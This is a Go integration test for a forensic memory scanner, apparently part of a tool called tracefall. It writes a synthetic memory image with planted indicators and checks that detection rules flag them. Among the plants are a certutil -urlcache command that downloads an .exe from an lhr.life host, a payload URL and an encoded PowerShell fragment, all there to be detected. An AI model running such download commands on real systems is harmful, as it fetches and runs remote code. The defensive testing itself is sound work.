package api

import (
	"encoding/base64"
	"encoding/binary"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"tracefall/internal/memscan"
	"tracefall/internal/model"
)

// nativeMemoryImage writes a synthetic sparse memory image that holds one of
// each thing the native scanner looks for:
//
//	block 0  a URL under lhr.life (memory_string_indicator / memory-ioc-indicator)
//	block 1  powershell -enc <base64> (memory_command_fragment / memory-encoded-powershell)
//	block 2  a PE header (memory_pe_header)
//	block 3  a real EVTX chunk from the repository fixture (memory_evtx_record)
//	block 4  cmd.exe /c certutil -urlcache (memory-command-fragment / memory-download-command)
//
// Five 1 MiB blocks hold data out of 64 MiB, so the connectivity pass warns
// (>90% zero) and memory-image-incomplete has a real incomplete image to
// report. Nothing outside those blocks is non-zero.
func nativeMemoryImage(t *testing.T, size int64) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "host.raw")
	f, err := os.Create(path)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	if err := f.Truncate(size); err != nil {
		t.Fatal(err)
	}
	write := func(off int64, b []byte) {
		t.Helper()
		if _, err := f.WriteAt(b, off); err != nil {
			t.Fatalf("writing %d bytes at %d: %v", len(b), off, err)
		}
	}
	// PowerShell's -EncodedCommand carries UTF-16LE text, base64-encoded; the
	// scanner decodes it back to text, so the fixture must encode it the way
	// the real one does.
	enc := base64.StdEncoding.EncodeToString(utf16leBytes("Write-Host hi"))
	write(0x100, []byte("http://abc123.lhr.life/payload"))
	write(1<<20+0x100, []byte("powershell.exe -enc "+enc))
	write(2<<20+0x80, testPEHeader(t))
	write(3<<20+0x1000, evtxChunkFixture(t))
	write(4<<20+0x100, []byte(`cmd.exe /c certutil -urlcache -f http://abc123.lhr.life/a.exe a.exe`))
	return path
}

// utf16leBytes encodes s as little-endian UTF-16, the layout a Windows wide
// string (and an -EncodedCommand payload) has.
func utf16leBytes(s string) []byte {
	u := utf16.Encode([]rune(s))
	b := make([]byte, len(u)*2)
	for i, r := range u {
		binary.LittleEndian.PutUint16(b[i*2:], r)
	}
	return b
}

// assertWrote fails when the image on disk does not hold the bytes a fixture
// claims to have written. Without it a bad offset would show up much later as
// "the scanner found nothing", which is the wrong diagnosis.
func assertWrote(t *testing.T, path string, off int64, want []byte) {
	t.Helper()
	f, err := os.Open(path)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	got := make([]byte, len(want))
	if _, err := f.ReadAt(got, off); err != nil {
		t.Fatalf("reading %d bytes at %d: %v", len(want), off, err)
	}
	if string(got) != string(want) {
		t.Fatalf("image bytes at %d = %q, want %q", off, got, want)
	}
}

// evtxChunkFixture returns the single 64 KiB chunk of the repository's
// synthetic-but-valid Security.evtx (4096-byte file header, then one chunk).
// The fixture is read, never modified, and the chunk is placed in the image
// byte for byte so its CRC still validates.
func evtxChunkFixture(t *testing.T) []byte {
	t.Helper()
	const fileHeader, chunkSize = 4096, 64 << 10
	raw, err := os.ReadFile(filepath.Join("..", "..", "testdata", "native_samples", "Security.evtx"))
	if err != nil {
		t.Fatal(err)
	}
	if len(raw) < fileHeader+chunkSize {
		t.Fatalf("Security.evtx is %d bytes, need at least %d", len(raw), fileHeader+chunkSize)
	}
	chunk := make([]byte, chunkSize)
	copy(chunk, raw[fileHeader:fileHeader+chunkSize])
	return chunk
}

// testPEHeader builds a syntactically valid PE32+ header (the same shape the
// memscan package's own fixture uses): DOS header, COFF header, optional
// header with a SizeOfImage, two sections and a CodeView debug entry. It is
// metadata, not a program.
func testPEHeader(t *testing.T) []byte {
	t.Helper()
	const (
		eLfanew   = 0x80
		sizeImage = 0x12000
		compile   = 0x5f000000
		debugRVA  = 0x2000
		debugRaw  = 0x430
	)
	pe := make([]byte, 0x460)
	put := func(at int, b ...byte) { copy(pe[at:], b) }
	u16 := func(at int, v uint16) { binary.LittleEndian.PutUint16(pe[at:], v) }
	u32 := func(at int, v uint32) { binary.LittleEndian.PutUint32(pe[at:], v) }

	put(0x00, 'M', 'Z')
	u32(0x3c, eLfanew)
	put(eLfanew, 'P', 'E', 0, 0)
	u16(eLfanew+4, 0x8664) // AMD64
	u16(eLfanew+6, 2)      // sections
	u32(eLfanew+8, compile)
	u16(eLfanew+20, 0xF0)   // SizeOfOptionalHeader
	u16(eLfanew+22, 0x0022) // executable, large address aware

	opt := eLfanew + 24
	u16(opt, 0x20b)
	u32(opt+56, sizeImage)
	u32(opt+108, 16) // NumberOfRvaAndSizes
	u32(opt+112+6*8, debugRVA)
	u32(opt+112+6*8+4, 28)

	sec := opt + 0xF0
	copy(pe[sec:], []byte(".text"))
	u32(sec+8, 0x1000)
	u32(sec+12, 0x1000)
	u32(sec+16, 0x200)
	u32(sec+20, 0x200)
	sec2 := sec + 40
	copy(pe[sec2:], []byte(".rdata"))
	u32(sec2+8, 0x1000)
	u32(sec2+12, debugRVA)
	u32(sec2+16, 0x200)
	u32(sec2+20, 0x400)

	u32(0x400, 2) // IMAGE_DEBUG_TYPE_CODEVIEW
	u32(0x404, 0x30)
	u32(0x408, debugRVA)
	u32(0x40c, debugRaw)
	copy(pe[debugRaw:], []byte("RSDS"))
	copy(pe[debugRaw+4:], []byte{
		0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88,
		0x99, 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff, 0x00,
	})
	u32(debugRaw+20, 3)
	copy(pe[debugRaw+24:], []byte(`C:\build\payload.pdb`))
	return pe
}

// The whole pipeline, with the production scanner and no Volatility:
//
//	discovery -> analysis_mode=native_only -> import -> memscan events stored
//	-> detection -> the four memory rules fire -> the import result counts them.
//
// Nothing here is faked except the image itself: the scanner is memscan@1, the
// rules are the registered detection rules, and the counts come from the
// database.
func TestMemoryIntegration_NativeOnlyEndToEnd(t *testing.T) {
	waitForMemoryScanGrace(t, 60*time.Second)
	svc := newTestService(t) // no Volatility runner: the native-only path
	svc.SetNativeScanner(memscan.New(memscan.Options{}))
	t.Cleanup(func() { svc.SetNativeScanner(nil) })

	c, err := svc.CreateCase("native e2e", "")
	if err != nil {
		t.Fatal(err)
	}
	const size = int64(64) << 20
	img := nativeMemoryImage(t, size)
	assertWrote(t, img, 4<<20+0x100, []byte(`cmd.exe /c certutil -urlcache -f http://abc123.lhr.life/a.exe a.exe`))

	res, err := svc.DiscoverEvidenceFromPath(c.ID, img)
	if err != nil {
		t.Fatalf("discovery: %v", err)
	}
	col := res.Collection

	rep, ok := svc.loadMemoryReport(c.ID, col.ID)
	if !ok {
		t.Fatal("no memory report after discovery")
	}
	if rep.AnalysisMode != memoryModeNativeOnly {
		t.Fatalf("analysis_mode = %q, want %q (no Volatility runner is configured)", rep.AnalysisMode, memoryModeNativeOnly)
	}
	if rep.AnalysisReason == "" {
		t.Error("native_only without a reason")
	}
	if rep.Coverage == nil || rep.Coverage.ScanStatus != "complete" {
		t.Fatalf("coverage = %+v", rep.Coverage)
	}
	if rep.CoverageWarning == "" {
		t.Fatal("a 64 MiB image with 5 MiB of data must carry a coverage warning")
	}

	ids, err := svc.EvidenceFileIDs(c.ID, col.ID, EvidenceFilter{})
	if err != nil || len(ids) != 1 {
		t.Fatalf("catalog holds %d files (%v), want 1", len(ids), err)
	}
	ires, err := svc.ImportEvidence(c.ID, col.ID, ids)
	if err != nil {
		t.Fatalf("import: %v", err)
	}

	// ---- the events memscan stored, with the contract's types and Extra keys
	events, err := svc.store.ListEvents(c.ID)
	if err != nil {
		t.Fatal(err)
	}
	seen := map[string]int{}
	var coverage, url, certutil, powershell, evtx, pe bool
	scannedBytes := int64(0)
	for _, e := range events {
		seen[e.EventType]++
		if e.ArtifactType != model.ArtifactMemoryAnalysis {
			t.Errorf("%s artifact_type = %q, want %q", e.EventType, e.ArtifactType, model.ArtifactMemoryAnalysis)
		}
		if e.Extra["timestamp_basis"] == "" {
			t.Errorf("%s carries no timestamp_basis", e.EventType)
		}
		if e.Extra["claim_scope"] != "" && e.Extra["claim_scope"] != "present_in_memory_at_acquisition" {
			t.Errorf("%s claim_scope = %q", e.EventType, e.Extra["claim_scope"])
		}
		switch e.EventType {
		case "memory_image_coverage":
			if e.Parser == memscan.Name {
				// memscan reports its own scan summary under the same
				// event type; it is the scanner's account of what it
				// read, separate from the image coverage row the API
				// writes. Keep the two apart here.
				if e.Extra["scanned_bytes"] == "" {
					t.Errorf("scanner coverage summary has no scanned_bytes: %+v", e.Extra)
				}
				break
			}
			coverage = true
			if e.Parser != memoryCoverageParser {
				t.Errorf("coverage parser = %q", e.Parser)
			}
			if e.Extra["analysis_mode"] != memoryModeNativeOnly {
				t.Errorf("coverage event analysis_mode = %q", e.Extra["analysis_mode"])
			}
			if e.Extra["coverage_warning"] == "" {
				t.Error("the coverage event does not carry the warning")
			}
			if e.Extra["data_bytes"] != "5242880" {
				t.Errorf("coverage data_bytes = %q, want the five 1 MiB blocks", e.Extra["data_bytes"])
			}
			if e.Extra["native_scanner"] != memscan.Name {
				t.Errorf("coverage event native_scanner = %q", e.Extra["native_scanner"])
			}
		case "memory_string_indicator":
			if !strings.Contains(e.Extra["indicator"], "lhr.life") {
				continue
			}
			url = true
			if e.Extra["kind"] != "url" {
				t.Errorf("indicator kind = %q", e.Extra["kind"])
			}
			if e.Extra["physical_offset"] == "" || e.Extra["native_scanner"] != memscan.Name {
				t.Errorf("indicator provenance = %+v", e.Extra)
			}
		case "memory_command_fragment":
			if strings.Contains(e.CommandLine, "certutil") {
				certutil = true
				if !strings.Contains(e.CommandLine, "-urlcache") {
					t.Errorf("certutil fragment = %q", e.CommandLine)
				}
			}
			if strings.Contains(e.CommandLine, "-enc") {
				powershell = true
				if e.Extra["decoded"] != "Write-Host hi" {
					t.Errorf("-enc fragment decoded = %q, want %q", e.Extra["decoded"], "Write-Host hi")
				}
			}
			if e.Extra["physical_offset"] == "" {
				t.Errorf("command fragment carries no physical_offset: %+v", e.Extra)
			}
		case "memory_evtx_record":
			evtx = true
			if e.Extra["carved_from_memory"] != "true" {
				t.Errorf("carved record extra = %+v", e.Extra)
			}
			if e.Extra["evtx_record_id"] == "" || e.Extra["evtx_channel"] == "" {
				t.Errorf("carved record lacks its record identity: %+v", e.Extra)
			}
		case "memory_pe_header":
			pe = true
			if e.Extra["pe_machine"] != "0x8664" || e.Extra["pe_size_of_image"] != "73728" {
				t.Errorf("PE extra = %+v", e.Extra)
			}
		}
	}
	if !coverage || !url || !certutil || !powershell || !evtx || !pe {
		t.Fatalf("missing event kinds: coverage=%v url=%v certutil=%v powershell=%v evtx=%v pe=%v (counts %v)",
			coverage, url, certutil, powershell, evtx, pe, seen)
	}
	for _, typ := range []string{"memory_image_coverage", "memory_string_indicator", "memory_command_fragment", "memory_evtx_record", "memory_pe_header"} {
		if seen[typ] == 0 {
			t.Errorf("no %s event was stored", typ)
		}
	}

	// ---- the import result counts what the native pass wrote
	if ires.NativeEventCount != len(events) {
		t.Errorf("ImportResult.NativeEventCount = %d, want the %d events the import wrote", ires.NativeEventCount, len(events))
	}
	if ires.NativeEventCount == 0 {
		t.Error("the native pass wrote events but the import result counted none")
	}
	// EventCount is parser output and stays 0 here: the native events are
	// not parser records. That is why they get their own field.
	if ires.EventCount != 0 || ires.NewEventCount != 0 {
		t.Errorf("parser event counts = %d/%d, want 0: the native analysis document holds no plugin rows", ires.EventCount, ires.NewEventCount)
	}
	if rep, _ = svc.loadMemoryReport(c.ID, col.ID); rep.Native == nil || rep.Native.Scanner != memscan.Name {
		t.Fatalf("memory report native = %+v", rep.Native)
	}
	scannedBytes = rep.Native.Scanned
	if scannedBytes != 5<<20 {
		t.Errorf("native scanned = %d bytes, want the five data blocks", scannedBytes)
	}

	// ---- detection over the stored events
	if _, err := svc.AnalyzeCase(c.ID); err != nil {
		t.Fatalf("analyze: %v", err)
	}
	findings, err := svc.store.ListFindings(c.ID)
	if err != nil {
		t.Fatal(err)
	}
	rules := map[string]bool{}
	for _, f := range findings {
		rules[f.RuleID] = true
	}
	for _, want := range []string{
		"memory-ioc-indicator",      // the lhr.life URL
		"memory-download-command",   // certutil -urlcache
		"memory-encoded-powershell", // powershell -enc with a decoded payload
		"memory-image-incomplete",   // the coverage warning
	} {
		if !rules[want] {
			t.Errorf("rule %s produced no finding over the imported memory events (rules seen: %v)", want, rules)
		}
	}
	if rules["memory-carved-evtx"] {
		t.Error("memory-carved-evtx must never produce a finding")
	}
}
